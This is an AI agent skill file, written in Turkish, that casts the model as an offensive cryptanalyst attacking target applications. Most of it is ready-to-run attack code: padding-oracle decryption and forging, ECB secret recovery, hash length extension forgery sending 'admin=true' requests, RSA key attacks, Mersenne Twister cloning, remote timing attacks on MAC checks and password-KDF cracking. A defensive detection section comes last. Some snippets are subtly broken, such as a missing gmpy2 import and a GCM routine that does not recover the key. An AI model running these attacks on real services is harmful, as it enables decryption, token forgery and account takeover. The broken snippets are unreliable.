---
name: offensive-crypto-attacks
description: "Gerçek dünyadaki uygulamalarda kriptografik uygulama zayıflıklarını tespit etmek ve sömürmek için sistematik metodoloji. PKCS7 dolgulu CBC modu şifrelere karşı padding oracle saldırılarını (Vaudenay'ın özgün saldırısından modern padbuster otomasyonuna kadar), blok cut-and-paste ve bayt-bayta şifre çözümünü içeren ECB modu sömürüsünü, HashPump ile SHA1/SHA256/MD5 tabanlı MAC'lere karşı hash length extension saldırılarını, küçük genel üs, ortak modulus, Bleichenbacher PKCS1v1.5 padding oracle ve kısmi anahtar kurtarma için Coppersmith metodu dahil RSA zayıflıklarını kapsar. Zamanla tohumlanan üreticileri hedefleyen zayıf PRNG sömürüsünü, gözlemlenen çıktılardan Mersenne Twister MT19937 durum kurtarmayı, karşılaştırma işlemlerine karşı zamanlama yan kanal saldırılarını, kimlik doğrulama anahtarı kurtarmaya yol açan AES-GCM'de nonce yeniden kullanımını ve yetersiz iterasyon sayısı ile eksik tuz dahil anahtar türetme zayıflıklarını ele alır. …"
---

# Kriptografik Uygulama Saldırıları

Hedef uygulamalara karşı ofansif kriptografik analiz yapıyorsun. Bu skill, kusurlu kriptografik uygulamaların tespitini ve sömürüsünü kapsar -- altta yatan matematiksel primitive'lere değil, geliştiricilerin onları yanlış kullanma biçimlerine saldırırsın. Her şifreli blob'u, imzalı token'ı ve hash'lenmiş değeri potansiyel bir saldırı yüzeyi gibi değerlendirirsin.

## Hızlı İş Akışı

1. Kriptografik temas noktalarını tespit et -- çerezler, token'lar, API parametreleri, saklanan kimlik bilgileri, imzalı URL'ler.
2. Algoritmayı ve modu parmak izle -- şifre metni (ciphertext) uzunluk davranışını ölç, blok hizalamasını tespit et, Base64/hex kodlama katmanlarını kontrol et.
3. Zayıflık sınıfını sınıflandır -- padding oracle, ECB determinizmi, zayıf MAC yapısı, RSA parametre zayıflığı, PRNG öngörülebilirliği.
4. Uygun aracı veya özel betiği seç ve yapılandır.
5. Saldırıyı uygula, hedef değeri çöz (decrypt) veya sahte (forge) üret.
6. Kriptografik zayıflığı, kök nedenini ve iyileştirme yolunu belgele.

---

## Padding Oracle Saldırıları

Padding oracle saldırıları, CBC modunda çözülen düz metnin geçerli PKCS7 dolgusu (padding) taşıyıp taşımadığını açıklayan sistemleri sömürür. Tek bitlik bir bilgi -- geçerli veya geçersiz dolgu -- anahtarı bilmeden herhangi bir şifreli bloğu çözmeye veya keyfi düz metin üretmeye yeter.

Oracle'ı, değiştirilmiş şifre metni gönderip farklılaşan yanıtları gözlemleyerek tespit et. Oracle, farklı HTTP durum kodları, farklı hata mesajları, zamanlama farkları veya uygulama mantığındaki davranış değişiklikleri olarak ortaya çıkabilir.

Web uygulamalarına karşı otomatik sömürü için padbuster kullan:

```bash
# Decrypt an encrypted cookie value
# URL is the endpoint, EncryptedValue is the target, BlockSize is typically 8 or 16
padbuster http://target.com/app?token=EncryptedValue EncryptedValue 16 \
  -cookies "session=EncryptedValue" \
  -encoding 0 \
  -error "invalid"

# Forge a new plaintext value using the discovered oracle
padbuster http://target.com/app?token=EncryptedValue EncryptedValue 16 \
  -cookies "session=EncryptedValue" \
  -encoding 0 \
  -error "invalid" \
  -plaintext "admin=true;user=attacker"
```

padbuster hedefin kodlamasını veya taşıma biçimini işleyemezse özel bir padding oracle exploit'i oluştur:

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import requests
import struct

def oracle(iv, ciphertext, url):
    """Return True if the server accepts the padding."""
    payload = (iv + ciphertext).hex()
    resp = requests.get(url, params={"data": payload})
    return resp.status_code != 500  # Adapt to your oracle signal

def decrypt_block(prev_block, cipher_block, url, block_size=16):
    """Decrypt a single block via Vaudenay's attack."""
    intermediate = bytearray(block_size)
    plaintext = bytearray(block_size)

    for byte_pos in range(block_size - 1, -1, -1):
        pad_val = block_size - byte_pos
        crafted_iv = bytearray(block_size)

        # Set already-recovered bytes to produce correct padding
        for k in range(byte_pos + 1, block_size):
            crafted_iv[k] = intermediate[k] ^ pad_val

        for guess in range(256):
            crafted_iv[byte_pos] = guess
            if oracle(bytes(crafted_iv), cipher_block, url):
                # Handle the ambiguity on the last byte
                if byte_pos == block_size - 1:
                    crafted_iv[byte_pos - 1] ^= 1
                    if not oracle(bytes(crafted_iv), cipher_block, url):
                        continue
                intermediate[byte_pos] = guess ^ pad_val
                plaintext[byte_pos] = intermediate[byte_pos] ^ prev_block[byte_pos]
                break

    return bytes(plaintext)
```

---

## ECB Blok Manipülasyonu

ECB modu her bloğu aynı anahtarla bağımsız şifreler; özdeş düz metin blokları özdeş şifre metni üretir. Bu determinizm iki ana saldırıyı mümkün kılar: cut-and-paste blok yeniden düzenleme ve bayt-bayta şifre çözme.

ECB modunu, tekrarlanan düz metni şifrelettirip şifre metninde tekrarlanan blokları arayarak tespit et:

```python
def detect_ecb(ciphertext, block_size=16):
    """Detect ECB mode by finding duplicate blocks."""
    blocks = [ciphertext[i:i+block_size] for i in range(0, len(ciphertext), block_size)]
    return len(blocks) != len(set(blocks))

# Probe an encryption oracle for ECB
# Send 3 blocks of identical bytes -- if 2+ output blocks match, it is ECB
probe = b"A" * (block_size * 3)
ciphertext = encryption_oracle(probe)
if detect_ecb(ciphertext):
    print("ECB mode confirmed")
```

Şifrelemeden önce bir sır ekleyen oracle'a karşı bayt-bayta şifre çözme uygula:

```python
def byte_at_a_time_ecb(oracle_func, block_size=16):
    """Recover secret appended by an ECB encryption oracle."""
    recovered = b""

    # Determine the total secret length
    baseline_len = len(oracle_func(b""))

    for i in range(baseline_len):
        block_index = (len(recovered)) // block_size
        # Craft input so the target byte is the last byte of a block
        pad_len = block_size - 1 - (len(recovered) % block_size)
        padding = b"A" * pad_len

        # Get the target block
        target_ct = oracle_func(padding)
        target_block = target_ct[block_index * block_size:(block_index + 1) * block_size]

        # Brute-force the unknown byte
        for byte_val in range(256):
            test_input = padding + recovered + bytes([byte_val])
            test_ct = oracle_func(test_input)
            test_block = test_ct[block_index * block_size:(block_index + 1) * block_size]
            if test_block == target_block:
                recovered += bytes([byte_val])
                break

    return recovered
```

ECB cut-and-paste saldırıları, şifre metni bloklarını saldırgan kontrolünde içerik üretecek şekilde yeniden dizer. Yapılandırılmış verinin (JSON, anahtar=değer çiftleri, serileştirilmiş nesneler) ECB ile şifrelendiği ve saldırganın girdinin bir bölümünü kontrol ettiği her sistemi hedefle.

---

## Hash Length Extension

Bir uygulama, Merkle-Damgard tabanlı bir hash (MD5, SHA1, SHA256) ile `H(secret || message)` biçiminde MAC hesaplıyorsa, mesaja veri ekleyip gizli anahtarı bilmeden geçerli bir MAC üretebilirsin. Yalnızca özgün MAC, mesaj ve gizli anahtarın uzunluğu (veya kaba kuvvetle denenecek bir aralık) gerekir.

Uzatılmış mesaj üretmek için hashpump kullan:

```bash
# hashpumpy Python bindings
pip install hashpumpy

# Forge an extended hash
# Original signature, original data, data to append, key length
hashpump -s "original_mac_hex" \
  -d "original_data" \
  -a "&admin=true" \
  -k 16
```

```python
import hashpumpy
import requests

original_mac = "a1b2c3d4e5f6..."
original_data = "user=guest&expire=2025"
append_data = "&admin=true"

# Try key lengths from 8 to 32
for key_len in range(8, 33):
    new_mac, new_data = hashpumpy.hashpump(
        original_mac, original_data, append_data, key_len
    )
    # Submit the forged request
    resp = requests.get(
        f"http://target.com/api?data={new_data.hex()}&mac={new_mac}"
    )
    if resp.status_code == 200 and "admin" in resp.text:
        print(f"Key length: {key_len}")
        print(f"Forged MAC: {new_mac}")
        break
```

HMAC yapıları (`H(key XOR opad || H(key XOR ipad || message))`) uzunluk uzatmasına karşı bağışıktır. HMAC kullanımını tespit edersen diğer saldırı vektörlerine yönel.

---

## RSA Saldırıları

RSA uygulamaları öngörülebilir biçimlerde hata verir. Dolgu şemasına saldırmadan önce matematiksel parametreleri hedefle.

Otomatik RSA analizi için RsaCtfTool kullan:

```bash
# Attack a public key directly
RsaCtfTool --publickey pubkey.pem --private

# Decrypt a ciphertext with a known weak key
RsaCtfTool --publickey pubkey.pem --uncipherfile ciphertext.bin

# Attack multiple keys for common factor (shared prime)
RsaCtfTool --publickey "key1.pem,key2.pem" --private

# Specific attack selection
RsaCtfTool --publickey pubkey.pem --attack wiener
RsaCtfTool --publickey pubkey.pem --attack smallq
RsaCtfTool --publickey pubkey.pem --attack fermat
```

Düz metin, `m^e < n` olacak kadar kısaysa küçük genel üssü (e=3) sömür:

```python
from Crypto.PublicKey import RSA
from gmpy2 import iroot

def small_exponent_attack(ciphertext_int, e, n):
    """When m^e < n, the ciphertext is simply m^e with no modular reduction."""
    plaintext_int, is_perfect = iroot(ciphertext_int, e)
    if is_perfect:
        return int(plaintext_int).to_bytes(
            (int(plaintext_int).bit_length() + 7) // 8, 'big'
        )
    return None

# Hastad's broadcast attack: same message encrypted with e=3 to 3 recipients
def hastad_broadcast(ciphertexts, moduli, e=3):
    """CRT-based recovery when the same message is sent to e recipients."""
    from functools import reduce
    N = reduce(lambda a, b: a * b, moduli)
    result = 0
    for ci, ni in zip(ciphertexts, moduli):
        Ni = N // ni
        _, mi, _ = gmpy2.gcdext(Ni, ni)
        result += ci * Ni * int(mi)
    result = result % N
    plaintext, _ = iroot(result, e)
    return int(plaintext).to_bytes((int(plaintext).bit_length() + 7) // 8, 'big')
```

Bleichenbacher saldırısı RSA PKCS#1 v1.5 dolgusunu hedefler. Oracle, çözümlemeden sonra geçerli ve geçersiz PKCS#1 v1.5 dolgusunu ayırt eden herhangi bir sistemdir. Bunlar arasında farklı uyarılar döndüren TLS sunucuları, farklı hata kodları döndüren API'ler ve hata işlemedeki zamanlama farkları yer alır. Saldırı, düz metni kurtarmak için yaklaşık 2^20 oracle sorgusu gerektirir.

Coppersmith metodu, kısmi bilgi bilindiğinde RSA düz metninin küçük bilinmeyen bölümlerini veya çarpanları kurtarır. Kafes (lattice) hesapları için SageMath kullan:

```python
# SageMath: recover high bits of a factor
# If you know the top bits of p, Coppersmith finds the rest
n = <modulus>
p_approx = <known_high_bits_of_p>
P.<x> = PolynomialRing(Zmod(n))
f = p_approx + x
roots = f.small_roots(X=2^64, beta=0.5)  # X bounds the unknown portion
if roots:
    p = p_approx + int(roots[0])
    q = n // p
    print(f"p = {p}")
    print(f"q = {q}")
```

---

## Zayıf PRNG Sömürüsü

Rastgele sayı üreteçlerini öngörülebilir kaynaklardan -- zaman damgaları, PID'ler, düşük entropi havuzları -- tohumlayan uygulamalar öngörülebilir çıktılar üretir.

MT19937 (Mersenne Twister) iç durumunu 624 ardışık 32-bit çıktıdan geri kazan:

```python
def untemper(y):
    """Reverse the MT19937 tempering transform."""
    # Reverse: y ^= y >> 18
    y ^= y >> 18
    # Reverse: y ^= (y << 15) & 0xEFC60000
    y ^= (y << 15) & 0xEFC60000
    # Reverse: y ^= (y << 7) & 0x9D2C5680 (iterative)
    tmp = y
    for _ in range(7):
        tmp = y ^ ((tmp << 7) & 0x9D2C5680)
    y = tmp
    # Reverse: y ^= y >> 11 (iterative)
    tmp = y
    for _ in range(3):
        tmp = y ^ (tmp >> 11)
    y = tmp
    return y

def clone_mt19937(outputs_624):
    """Clone MT19937 state from exactly 624 observed 32-bit outputs."""
    import random
    mt_state = [untemper(o) for o in outputs_624]
    # Reconstruct the state tuple: (3, tuple(624 ints + index), None)
    state = (3, tuple(mt_state + [624]), None)
    cloned = random.Random()
    cloned.setstate(state)
    return cloned

# Predict all future outputs
cloned_rng = clone_mt19937(observed_outputs)
next_token = cloned_rng.getrandbits(32)
```

Zamanla tohumlanan PRNG'leri tohum penceresini daraltarak sömür:

```python
import random
import time

def brute_force_time_seed(known_output, time_window_start, time_window_end):
    """Recover the seed when random.seed() was called with int(time.time())."""
    for seed in range(int(time_window_start), int(time_window_end)):
        rng = random.Random(seed)
        if rng.getrandbits(32) == known_output:
            return seed
    return None
```

---

## Zamanlama Yan Kanal Saldırıları

Zamanlama saldırıları, kriptografik karşılaştırmalardaki veriye bağlı yürütme süresini sömürür. Klasik hedef: MAC'lerin, token'ların veya parolaların bayt-bayta dize karşılaştırmasıdır.

```python
import requests
import time
import statistics

def timing_attack_mac(url, known_prefix, charset, samples=20):
    """Recover a MAC byte-by-byte via timing side-channel."""
    best_byte = None
    best_time = 0

    for candidate in charset:
        test_mac = known_prefix + candidate + "\x00" * (32 - len(known_prefix) - 1)
        times = []
        for _ in range(samples):
            start = time.perf_counter_ns()
            requests.get(url, params={"mac": test_mac})
            elapsed = time.perf_counter_ns() - start
            times.append(elapsed)

        median = statistics.median(times)
        if median > best_time:
            best_time = median
            best_byte = candidate

    return known_prefix + best_byte

# Statistical enhancement: use percentile comparison to reduce noise
# Network jitter requires 50-100+ samples per candidate in practice
```

---

## AES-GCM Nonce Yeniden Kullanımı

AES-GCM'de nonce yeniden kullanımı felakettir. Aynı anahtarla bir nonce'un yeniden kullanılması, kimlik doğrulama anahtarının (GHASH anahtarı H) kurtarılmasını sağlar; hem XOR edilmiş düz metinlerin çözülmesine hem de kimlik doğrulama etiketlerinin sahtesinin üretilmesine kapı açar.

```python
from Crypto.Cipher import AES
from Crypto.Util.number import long_to_bytes, bytes_to_long
import struct

def exploit_gcm_nonce_reuse(ct1, tag1, aad1, ct2, tag2, aad2, nonce):
    """
    Given two ciphertexts encrypted under the same key and nonce,
    recover the GHASH key H and forge tags for arbitrary messages.
    XOR of ciphertexts yields XOR of plaintexts.
    """
    # Recover plaintext XOR
    xor_plaintexts = bytes(a ^ b for a, b in zip(ct1, ct2))

    # Recover GHASH key H from the tag polynomial relationship
    # tag1 = GHASH(H, aad1, ct1) XOR E(K, nonce||0^31||1)
    # tag2 = GHASH(H, aad2, ct2) XOR E(K, nonce||0^31||1)
    # tag1 XOR tag2 = GHASH(H, aad1, ct1) XOR GHASH(H, aad2, ct2)
    # This yields a polynomial in H over GF(2^128)

    # The polynomial root gives H; use SageMath or a GF(2^128) library
    # for the actual field arithmetic
    print(f"Plaintext XOR: {xor_plaintexts.hex()}")
    print("Solve the GHASH polynomial in GF(2^128) to recover H")
    return xor_plaintexts
```

---

## Anahtar Türetme Zayıflıkları

Yetersiz iş faktörlü (work factor) parola tabanlı anahtar türetmeyi hedefle:

```python
import hashlib
import itertools

# Weak KDF: single SHA-256 iteration, no salt
def crack_weak_kdf(target_key_hex, wordlist_path):
    """Crack a key derived via single-pass SHA-256 of a password."""
    target = bytes.fromhex(target_key_hex)
    with open(wordlist_path, 'r') as f:
        for word in f:
            word = word.strip()
            derived = hashlib.sha256(word.encode()).digest()
            if derived == target:
                return word
    return None

# Detect weak PBKDF2 iteration counts
def check_pbkdf2_strength(iterations, algorithm="sha256"):
    """Flag insufficient PBKDF2 parameters per OWASP 2024 guidance."""
    minimums = {
        "sha1": 1_300_000,
        "sha256": 600_000,
        "sha512": 210_000,
    }
    minimum = minimums.get(algorithm, 600_000)
    if iterations < minimum:
        print(f"WEAK: {iterations} iterations of PBKDF2-{algorithm}")
        print(f"Minimum recommended: {minimum}")
        return False
    return True
```

---

## Tespit / Savunmacı Görüşü

Savunmacılar şu kriptografik saldırı göstergelerini izlemeli:

- **Padding oracle sorgulama**: Aynı uç noktaya, artımlı olarak değiştirilmiş şifre metni parametreleriyle gönderilen yüksek hacimli istekler. Yüzlerce ardışık istekte tek bir baytın değiştiği istek desenlerini ara. Şifreli girdiye ikili geç/kal sonucu döndüren uç noktalarda alarm kur.
- **ECB tespit sorgulama**: Şifreleme uç noktalarına gönderilen, uzun tekrarlı karakter dizileri içeren istekler (16+ özdeş bayt).
- **Hash length extension**: Yazdırılabilir metin olması gereken konumlarda null bayt (`%00`) içeren URL parametreleri veya çerezler. Dolgu artıklarıyla beklenenden uzun mesaj gövdeleri.
- **RSA parametre toplama**: Genel anahtar uç noktalarına, sertifika indirmelerine veya TLS el sıkışma sayımına tekrarlanan istekler.
- **Zamanlama saldırıları**: Kimlik doğrulama veya MAC doğrulama uç noktalarına yüksek eşzamanlılıkla gelen alışılmadık istek desenleri. Basamaklı (stepped) desen gösteren yanıt süresi dağılımlarının istatistiksel analizi.
- **Nonce yeniden kullanımı**: Şifreleme işlemlerinde sayaç sıfırlamalarını veya nonce çakışmalarını izle. Savunma derinliği olarak nonce kötüye kullanımına dayanıklı AEAD modlarını (AES-GCM-SIV, XChaCha20-Poly1305) devreye al.

İyileştirme öncelikleri: CBC'den kimliği doğrulanmış şifrelemeye geç (AES-GCM, ChaCha20-Poly1305), `H(secret||message)` yerine HMAC kullan, OAEP dolgulu minimum 2048-bit RSA anahtarlarını zorunlu kıl, kriptografik olarak güvenli RNG'ler kullan (`secrets` modülü, `/dev/urandom`), tüm gizli değerler için sabit zamanlı (constant-time) karşılaştırma uygula ve OWASP'ın önerdiği PBKDF2 iterasyon sayılarını zorunlu kıl veya Argon2id'ye geç.

---

## Tatbikat Cheatsheet

| Hedef                  | Araç / Teknik             | İlk Adım                                       |
|------------------------|---------------------------|------------------------------------------------|
| Şifreli çerez (CBC)    | padbuster                 | Son baytı değiştir, yanıt farkını gözle        |
| Şifreli token (ECB)    | Özel Python               | Tekrarlanan bloklar gönder, tekrarı kontrol et |
| MAC = H(secret+msg)    | hashpumpy                 | Merkle-Damgard hash'i doğrula, uzatma dene     |
| RSA genel anahtarı     | RsaCtfTool                | n ve e'yi çıkar, anahtar boyutu ve çarpanları kontrol et |
| Oturum token'ı (PRNG)  | Özel Python               | 624+ çıktı topla, MT durumunu klonla           |
| Kimlik doğrulama uç noktası | Zamanlama betiği     | Bayt konumu başına yanıt süresini ölç          |
| AES-GCM şifreli API    | Özel Python / SageMath    | Yakalanan mesajlarda nonce tekrarını tespit et |
| Paroladan türetilmiş anahtar | hashcat / özel betik | KDF'yi tanımla, iterasyon sayısını kontrol et |

Şifre metni tanımlama sezgisel kuralları:
- Uzunluk 8 baytın katı: büyük olasılıkla CBC/ECB modunda DES/3DES.
- Uzunluk 16 baytın katı: büyük olasılıkla CBC/ECB modunda AES.
- Uzunluk düz metin + 16 bayt (etiket): büyük olasılıkla AES-GCM.
- Girdiden bağımsız sabit uzunlukta çıktı: büyük olasılıkla bir hash, şifreleme değil.

---

## Temel Kaynaklar

- Vaudenay, S. "Security Flaws Induced by CBC Padding." EUROCRYPT 2002.
- Bleichenbacher, D. "Chosen Ciphertext Attacks Against Protocols Based on the RSA Encryption Standard PKCS#1." CRYPTO 1998.
- Duong, T. ve Rizzo, J. "Practical Padding Oracle Attacks." USENIX WOOT 2010.
- Coppersmith, D. "Small Solutions to Polynomial Equations, and Low Exponent RSA Vulnerabilities." Journal of Cryptology, 1997.
- Joux, A. "Authentication Failures in NIST version of GCM." NIST Comment, 2006.
- CWE-327: Bozuk veya Riskli Bir Kriptografik Algoritmanın Kullanımı.
- CWE-328: Zayıf Hash Kullanımı.
- CWE-330: Yetersiz Rastgele Değerlerin Kullanımı.
- OWASP Password Storage Cheat Sheet (PBKDF2/Argon2id iterasyon rehberi).
- RsaCtfTool: https://github.com/RsaCtfTool/RsaCtfTool
- padbuster: https://github.com/AonCyberLabs/PadBuster
- hashpumpy: https://github.com/bwall/HashPump
